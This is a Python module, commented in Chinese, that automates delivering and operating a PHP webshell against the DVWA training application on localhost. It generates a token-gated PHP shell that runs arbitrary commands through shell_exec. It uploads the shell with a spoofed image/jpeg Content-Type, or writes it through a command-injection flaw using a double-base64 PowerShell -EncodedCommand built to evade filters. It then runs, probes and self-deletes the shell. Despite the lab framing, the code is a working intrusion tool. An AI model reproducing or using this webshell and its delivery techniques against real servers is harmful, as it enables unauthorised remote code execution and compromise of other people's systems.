"""DVWA webshell 投递 / 管理 —— 仅用于本地授权实验环境。

两条自动化投递路径：
    upload   通过 /vulnerabilities/upload/ 上传（low/medium 可用）
    rce      通过 /vulnerabilities/exec/ 写文件（low/medium 可用）

high 级别两条都不通（见 README 15.1），需要手工走 SQL 注入 OUTFILE 或改配置。

webshell 本体刻意做到最小：口令校验 + 只执行一条命令 + 可自毁，
不引入持久化、不反弹连接、不批量操作。
"""

from __future__ import annotations

import base64
import json
import time
import urllib.parse
import uuid
from pathlib import Path

import requests

from .client import LEVELS, AuthError, TargetError, parse_cookie_string
from .console import Console

DEFAULT_UPLOAD_TARGET = "http://127.0.0.1/vulnerabilities/upload/"
DEFAULT_EXEC_TARGET = "http://127.0.0.1/vulnerabilities/exec/"
DEFAULT_SQLI_TARGET = "http://127.0.0.1/vulnerabilities/sqli/"

UPLOAD_SUBDIR = "hackable/uploads"
DEFAULT_SHELL_NAME = "dsh.php"
# phpstudy 的站点根目录（用于 RCE 路径写绝对路径）
DEFAULT_WEB_ROOT = r"C:\phpstudy_pro\WWW"

OK_MARKER = "上传成功"
PROBE_MARKER = "DSH_OK"
DELETE_MARKER = "DSH_DEL"
DELETE_FAIL_MARKER = "DSH_DEL_FAIL"
EXEC_MARKER = "DSH_EXEC"

# 投递成功后把 url / token 记下来，后续 run / delete 不用再手抄
STATE_FILE = Path(__file__).resolve().parent.parent / "webshell_state.json"


def _load_state() -> dict:
    try:
        return json.loads(STATE_FILE.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return {}


def _save_state(data: dict) -> None:
    try:
        STATE_FILE.write_text(
            json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8"
        )
    except OSError:
        pass


def _clear_state() -> None:
    try:
        STATE_FILE.unlink()
    except OSError:
        pass


# --------------------------------------------------------------------------
# webshell 本体
# --------------------------------------------------------------------------
def build_shell_php(token: str) -> str:
    """生成最小 webshell。

    只有拿到正确口令才会执行；支持一次一条命令；带自毁参数。
    """
    return (
        "<?php\n"
        "// DVWA local lab only - minimal webshell\n"
        f"$k = isset($_POST['k']) ? $_POST['k'] : '';\n"
        f"if ($k !== '{token}') {{ http_response_code(404); exit; }}\n"
        "if (isset($_POST['d'])) { echo @unlink(__FILE__) ? 'DSH_DEL' : 'DSH_DEL_FAIL'; exit; }\n"
        "$c = isset($_POST['c']) ? $_POST['c'] : '';\n"
        "if ($c === '') { echo 'DSH_OK'; exit; }\n"
        "echo 'DSH_EXEC';\n"
        "echo shell_exec($c . ' 2>&1');\n"
    )


def new_token() -> str:
    return "DSH" + uuid.uuid4().hex[:12]


# --------------------------------------------------------------------------
# 客户端
# --------------------------------------------------------------------------
def _session(cookie: str | None, level: str) -> requests.Session:
    session = requests.Session()
    session.trust_env = False              # 不走系统代理
    session.cookies.update(parse_cookie_string(cookie))
    session.cookies["security"] = level
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) DSH-Webshell",
        "Accept": "text/html,*/*;q=0.8",
    })
    return session


class WebshellClient:
    """管理一个已投递的 webshell。"""

    def __init__(self, url: str, token: str, timeout: float = 20.0,
                 cookie: str | None = None, level: str = "low",
                 console: Console | None = None):
        self.url = url
        self.token = token
        self.timeout = timeout
        self.level = level
        self.console = console or Console(color=False)
        self.request_count = 0
        self.session = _session(cookie, level)

    def _post(self, data: dict) -> tuple[int, str]:
        data = dict(data)
        data["k"] = self.token
        try:
            response = self.session.post(self.url, data=data, timeout=self.timeout)
        except requests.RequestException as exc:
            raise TargetError(f"webshell 请求失败: {exc}") from exc
        self.request_count += 1
        return response.status_code, response.text

    def _exists(self) -> bool | None:
        """判断 webshell 状态。

        True  = 文件在，口令正确
        False = 文件不在（Apache 的 404 页面）
        None  = 不确定（返回了空白 404，说明是 webshell 自己拒绝了口令）

        区分依据：口令错时我们的 PHP 主动 `http_response_code(404); exit;`，
        响应体是空的；文件真没了时是 Apache 的错误页，带一段 HTML。
        """
        status, text = self._post({})
        if status == 200 and PROBE_MARKER in text:
            return True
        if status == 404:
            lowered = text.lower()
            if "not found" in lowered or "apache" in lowered or len(text.strip()) > 20:
                return False
            return None
        return None

    def probe(self) -> bool:
        """确认 webshell 还在、口令正确。"""
        return self._exists() is True

    def status(self) -> str:
        """三态诊断，给 -a probe 用。"""
        return {True: "live", False: "gone", None: "denied"}[self._exists()]

    def run(self, command: str) -> str:
        """执行一条命令，返回去掉标记后的输出。"""
        status, text = self._post({"c": command})
        if status != 200:
            raise TargetError(f"webshell 返回 HTTP {status}")
        if PROBE_MARKER in text and EXEC_MARKER not in text:
            raise AuthError("webshell 口令不匹配（token 不对或文件被替换）")
        if EXEC_MARKER in text:
            text = text.split(EXEC_MARKER, 1)[1]
        return text.strip()

    def delete(self) -> bool:
        """自毁，并确认文件真的不可访问了。"""
        state = self._exists()
        if state is None:
            return False                    # 口令不对，别把 404 当成功
        if state is False:
            return True                     # 确认本来就不在了

        try:
            status, text = self._post({"d": "1"})
        except TargetError:
            return False
        if status != 200 or DELETE_FAIL_MARKER in text:
            return False                    # unlink 失败（权限/占用）
        if DELETE_MARKER not in text:
            return False
        return self._exists() is False      # 再查一次，必须是 Apache 404 才算真删掉


# --------------------------------------------------------------------------
# 投递：文件上传模块
# --------------------------------------------------------------------------
def deploy_upload(target: str, cookie: str | None, level: str, name: str,
                  php: str, timeout: float = 20.0,
                  console: Console | None = None) -> dict:
    """通过 DVWA 文件上传模块投递。

    low：无校验，直传 .php
    medium：只校验客户端可控的 Content-Type，伪装成 image/jpeg 即可
    high：扩展名白名单 + getimagesize()，.php 传不上去
    """
    console = console or Console(color=False)
    session = _session(cookie, level)
    started = time.perf_counter()

    files = {"uploaded": (name, php.encode("utf-8"), "image/jpeg")}
    data = {"Upload": "Upload"}
    try:
        response = session.post(target, files=files, data=data, timeout=timeout)
    except requests.RequestException as exc:
        raise TargetError(f"上传请求失败: {exc}") from exc

    elapsed = round(time.perf_counter() - started, 2)

    final_url = getattr(response, "url", "") or ""
    if "login.php" in final_url or "vulnerable_code_area" not in response.text:
        raise AuthError(
            "未获取到上传页面（被跳回 login.php 或页面结构不符），会话可能已失效"
        )

    parsed = urllib.parse.urlparse(target)
    shell_url = f"{parsed.scheme}://{parsed.netloc}/{UPLOAD_SUBDIR}/{name}"

    ok = OK_MARKER in response.text
    message = ""
    if not ok:
        if "只能接受jpeg或png图像" in response.text:
            message = (
                "被 high 级别的扩展名/getimagesize 校验拦下："
                "需要先构造带合法图片头的 jpg，且 .php 扩展名无法通过"
            )
        else:
            message = "响应里没有「上传成功」，上传可能被拦截"

    return {
        "path": "upload",
        "ok": ok,
        "url": shell_url,
        "message": message,
        "requests": 1,
        "elapsed": elapsed,
    }


# --------------------------------------------------------------------------
# 投递：RCE 写文件
# --------------------------------------------------------------------------
def deploy_rce(target: str, cookie: str | None, level: str, abs_path: str,
               php: str, timeout: float = 20.0,
               console: Console | None = None) -> dict:
    """通过命令执行漏洞把 PHP 写到磁盘。

    用两层 base64 规避所有特殊字符：PHP 内容 base64 后塞进一句 PowerShell，
    整句再 base64 成 -EncodedCommand，payload 里不含 & | < > ( ) $ 等字符。
    """
    from .rce import RceEngine

    console = console or Console(color=False)
    started = time.perf_counter()

    if level == "high":
        return {
            "path": "rce",
            "ok": False,
            "url": "",
            "message": (
                "high 级别会过滤 ( ) $ - 反引号，写不进任何含函数调用的 PHP；"
                "请改用上传模块或 SQL 注入 OUTFILE"
            ),
            "requests": 0,
            "elapsed": 0.0,
        }

    engine = RceEngine(
        target=target, cookie=cookie, level=level,
        timeout=timeout, console=console,
    )
    if not engine.detect():
        return {
            "path": "rce",
            "ok": False,
            "url": "",
            "message": "命令执行点不可用，无法写文件",
            "requests": engine.session.request_count,
            "elapsed": round(time.perf_counter() - started, 2),
        }

    inner = base64.b64encode(php.encode("utf-8")).decode("ascii")
    script = (
        f"$p='{abs_path}';"
        f"$b='{inner}';"
        "$d=[Convert]::FromBase64String($b);"
        "[IO.File]::WriteAllBytes($p,$d)"
    )
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    command = f"powershell -NoProfile -EncodedCommand {encoded}"

    engine.execute(command)
    check, _ = engine.execute(f'if exist "{abs_path}" (echo DSH_FILE_YES)')

    ok = "DSH_FILE_YES" in (check or "")
    return {
        "path": "rce",
        "ok": ok,
        "url": "",
        "message": "" if ok else "写文件失败（目录不可写 / PowerShell 被策略限制）",
        "requests": engine.session.request_count,
        "elapsed": round(time.perf_counter() - started, 2),
    }


# --------------------------------------------------------------------------
# 一站式入口
# --------------------------------------------------------------------------
def run_webshell(args, console: Console) -> dict:
    """按参数对象执行投递 / 执行 / 删除。"""
    action = getattr(args, "action", "deploy") or "deploy"
    level = getattr(args, "level", "low")
    cookie = getattr(args, "cookie", None)
    timeout = float(getattr(args, "timeout", 20) or 20)
    name = getattr(args, "name", None) or DEFAULT_SHELL_NAME
    web_root = (getattr(args, "web_root", None) or DEFAULT_WEB_ROOT).rstrip("\\/")

    state = _load_state() if action in ("run", "cmd", "delete") else {}
    token_explicit = getattr(args, "token", None) or state.get("token")
    token = token_explicit or new_token()

    # webshell 的落地地址是可推导的：<站点>/hackable/uploads/<name>
    # 所以即使用户删掉了 webshell_state.json，只要手上还有 token 就还能操作
    origin = urllib.parse.urlparse(
        getattr(args, "target", None) or DEFAULT_UPLOAD_TARGET
    )
    guess_url = f"{origin.scheme}://{origin.netloc}/{UPLOAD_SUBDIR}/{name}"
    stored_url = getattr(args, "url", None) or state.get("url") or ""
    if not stored_url and action != "deploy":
        stored_url = guess_url

    entry: dict = {
        "mode": "webshell",
        "action": action,
        "level": level,
        "target": getattr(args, "target", None) or DEFAULT_UPLOAD_TARGET,
        "path": "",
        "url": "",
        "token": token,
        "ok": False,
        "message": "",
        "outputs": [],
        "requests": 0,
        "elapsed": 0.0,
        "error": None,
    }

    started = time.perf_counter()
    try:
        if action == "deploy":
            php = build_shell_php(token)
            method = getattr(args, "method", "auto") or "auto"
            abs_path = f"{web_root}\\{UPLOAD_SUBDIR.replace('/', chr(92))}\\{name}"

            if method in ("auto", "upload"):
                console.section("路径 1：文件上传模块")
                result = deploy_upload(
                    getattr(args, "target", None) or DEFAULT_UPLOAD_TARGET,
                    cookie, level, name, php, timeout, console,
                )
                entry.update(
                    path=result["path"], ok=result["ok"], url=result["url"],
                    message=result["message"],
                )
                entry["requests"] += result["requests"]
                if result["ok"]:
                    console.ok(f"上传成功 -> {result['url']}")
                else:
                    console.warn(result["message"])
                if not result["ok"] and method == "upload":
                    entry["error"] = result["message"]
                    return entry

            if not entry["ok"] and method in ("auto", "rce") and level != "high":
                console.section("路径 2：命令执行写文件")
                result = deploy_rce(
                    getattr(args, "exec_target", None) or DEFAULT_EXEC_TARGET,
                    cookie, level, abs_path, php, timeout, console,
                )
                entry["requests"] += result["requests"]
                if result["ok"]:
                    entry.update(
                        path=result["path"],
                        url=(
                            f"http://{urllib.parse.urlparse(DEFAULT_EXEC_TARGET).netloc}"
                            f"/{UPLOAD_SUBDIR}/{name}"
                        ),
                        ok=True, message="",
                    )
                    console.ok(f"写入成功 -> {entry['url']}")
                else:
                    entry["message"] = (entry["message"] + " / " + result["message"]).strip(" /")
                    console.warn(result["message"])

            if not entry["ok"]:
                entry["error"] = entry["message"] or "两条路径都没成功"
                return entry

            # 验证
            console.section("验证")
            client = WebshellClient(
                entry["url"], token, timeout=timeout,
                cookie=cookie, level=level, console=console,
            )
            if client.probe():
                entry["ok"] = True
                console.ok(f"webshell 可用: {entry['url']}")
                console.kv("口令参数", f"k={token}")
                info = client.run("whoami")
                entry["outputs"].append({"cmd": "whoami", "output": info})
                console.kv("whoami", info or "(空)")
                entry["requests"] += client.request_count
                _save_state({
                    "url": entry["url"],
                    "token": token,
                    "level": level,
                    "name": name,
                    "at": time.strftime("%Y-%m-%d %H:%M:%S"),
                })
                console.info("地址和口令已记录到 webshell_state.json，后续不用再手抄：")
                console.info("  python webshell.py -a run -x whoami")
                console.info("  python webshell.py -a delete")
            else:
                entry["ok"] = False
                entry["error"] = "文件已写入但 webshell 无响应（PHP 未执行 / 路径不对）"

        elif action in ("run", "cmd"):
            url = stored_url
            entry["url"] = url
            if not url:
                entry["error"] = (
                    "没有可用的 webshell 地址：先跑一次 -a deploy"
                    "（成功后会自动记录），或用 --url/--token 指定"
                )
                return entry
            client = WebshellClient(url, token, timeout=timeout,
                                    cookie=cookie, level=level, console=console)
            if not client.probe():
                if not token_explicit:
                    entry["error"] = (
                        f"{url} 无响应或口令不对。本次没有可用的 token"
                        "（刚才是随机生成的），webshell_state.json 也不存在——"
                        "--token 传入之前 deploy 打印的口令，或重新 -a deploy"
                    )
                else:
                    entry["error"] = (
                        f"{url} 无响应或口令不匹配（当前 token={token}）。"
                        "若文件被重新投递过，口令会变；文件也可能已被删除"
                    )
                return entry
            commands = []
            for item in getattr(args, "cmd", None) or []:
                for line in str(item).replace("\r", "\n").split("\n"):
                    if line.strip():
                        commands.append(line.strip())
            for command in commands:
                output = client.run(command)
                entry["outputs"].append({"cmd": command, "output": output})
                console.write(console.paint(f"$ {command}", "cyan"))
                for line in (output or "(空)").splitlines():
                    console.write("  " + line)
            entry["ok"] = True
            entry["url"] = url
            entry["requests"] = client.request_count

        elif action == "probe":
            url = stored_url
            entry["url"] = url
            client = WebshellClient(url, token, timeout=timeout,
                                    cookie=cookie, level=level, console=console)
            state = client.status()
            entry["requests"] = client.request_count
            entry["ok"] = state == "live"
            if state == "live":
                console.ok(f"文件在，口令正确: {url}")
            elif state == "gone":
                console.info(f"文件不在（Apache 404）: {url}")
                entry["message"] = "已被删除，或从未成功投递"
            else:
                entry["error"] = (
                    f"文件在但口令不对（webshell 主动返回空白 404）。"
                    f"当前 token={token}；用 --token 传入正确口令，或重新 -a deploy"
                )

        elif action == "delete":
            url = stored_url
            entry["url"] = url
            if not url:
                entry["error"] = (
                    "没有可用的 webshell 地址（webshell_state.json 不存在）。"
                    "两个办法：① 先 -a deploy 覆盖旧文件并取得新口令，再 -a delete；"
                    "② 直接删除文件：Remove-Item "
                    f"{web_root}\\hackable\\uploads\\{name} -Force"
                )
                return entry
            client = WebshellClient(url, token, timeout=timeout,
                                    cookie=cookie, level=level, console=console)
            removed = client.delete()
            entry["ok"] = removed
            entry["url"] = url
            entry["requests"] = client.request_count
            if removed:
                _clear_state()
                console.ok("webshell 已自毁（文件已删除，并确认不可访问）")
            else:
                reason = (
                    "没有可用的 token（本次是随机生成的）"
                    if not token_explicit
                    else f"token {token} 不匹配，或文件被占用 / 无删除权限"
                )
                entry["error"] = f"自毁失败：{reason}"
                console.warn(entry["error"])
                console.info(
                    f"手工删除：Remove-Item {web_root}\\hackable\\uploads\\{name} -Force"
                )

        else:
            entry["error"] = f"未知动作 {action!r}"

    except (AuthError, TargetError) as exc:
        console.err(str(exc))
        entry["error"] = str(exc)
    except Exception as exc:                                   # noqa: BLE001
        console.err(f"内部错误: {type(exc).__name__}: {exc}")
        if getattr(args, "verbose", False):
            import traceback
            traceback.print_exc()
        entry["error"] = f"{type(exc).__name__}: {exc}"
    finally:
        entry["elapsed"] = round(time.perf_counter() - started, 2)

    return entry


__all__ = [
    "DEFAULT_UPLOAD_TARGET",
    "DEFAULT_EXEC_TARGET",
    "DEFAULT_SQLI_TARGET",
    "DEFAULT_WEB_ROOT",
    "DEFAULT_SHELL_NAME",
    "UPLOAD_SUBDIR",
    "WebshellClient",
    "build_shell_php",
    "deploy_rce",
    "deploy_upload",
    "new_token",
    "run_webshell",
]
